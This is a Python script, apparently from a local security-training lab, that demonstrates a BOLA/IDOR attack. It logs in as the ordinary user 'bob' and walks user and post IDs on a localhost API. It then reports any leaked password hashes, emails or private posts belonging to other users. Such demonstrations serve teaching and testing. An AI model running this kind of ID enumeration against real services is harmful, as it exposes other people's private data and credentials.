"""
Ataque 1: BOLA / IDOR (Broken Object Level Authorization)
-----------------------------------------------------------
Demonstra como um usuário comum ("bob"), autenticado legitimamente, consegue
ler os dados e os posts PRIVADOS de outros usuários apenas incrementando o
ID na URL — a API nunca verifica se o recurso pertence a quem está pedindo.

Uso:
    python attacks/01_bola_idor.py
"""
import os

import requests

API_PORT = os.environ.get("API_PORT", "5000")
if API_PORT not in {"5000", "5001"}:
    raise SystemExit("API_PORT deve ser 5000 ou 5001; o alvo é restrito ao laboratório local.")
BASE_URL = f"http://127.0.0.1:{API_PORT}"
BOB_PASSWORD = os.environ.get("API_PASSWORD", "123456")


def login(username, password):
    r = requests.post(f"{BASE_URL}/api/login",
                       json={"username": username, "password": password})
    r.raise_for_status()
    return r.json()["token"]


def main():
    print("[*] Autenticando como usuário comum 'bob' (sem privilégio de admin)...")
    token = login("bob", BOB_PASSWORD)
    headers = {"Authorization": f"Bearer {token}"}
    profile_data_exposed = False
    foreign_private_post_exposed = False

    print("\n[*] Enumerando /api/users/<id> de 1 a 3 (deveria ser bloqueado para ids != bob)...")
    for user_id in range(1, 4):
        r = requests.get(f"{BASE_URL}/api/users/{user_id}", headers=headers)
        if r.ok:
            data = r.json()
            if "password_hash" in data:
                profile_data_exposed = True
                print(f"    -> user_id={user_id}: username={data.get('username')!r} "
                      f"email={data.get('email')!r} is_admin={data.get('is_admin')} "
                      f"password_hash={data['password_hash'][:20]}...  <-- VAZOU")
            else:
                print(f"    -> user_id={user_id}: username={data.get('username')!r} "
                      "perfil sem campos sensíveis")
        else:
            print(f"    -> user_id={user_id}: bloqueado ({r.status_code})")

    print("\n[*] Enumerando posts privados /api/posts/<id> de 1 a 4...")
    for post_id in range(1, 5):
        r = requests.get(f"{BASE_URL}/api/posts/{post_id}", headers=headers)
        if r.ok:
            data = r.json()
            if data.get("is_private"):
                if data["owner_id"] != 2:
                    foreign_private_post_exposed = True
                    print(f"    -> post_id={post_id} (PRIVADO de owner_id={data['owner_id']}): "
                          f"{data['title']!r} -> {data['content']!r}  <-- VAZOU")
                else:
                    print(f"    -> post_id={post_id} (privado do próprio bob): "
                          f"{data['title']!r}")
            else:
                print(f"    -> post_id={post_id} (público): {data['title']!r}")
        else:
            print(f"    -> post_id={post_id}: bloqueado ({r.status_code})")

    if profile_data_exposed or foreign_private_post_exposed:
        print("\n[!] Resultado: dados de outros usuários ou posts privados foram expostos.")
    else:
        print("\n[*] Resultado: as proteções impediram o acesso a perfis e posts alheios.")


if __name__ == "__main__":
    main()
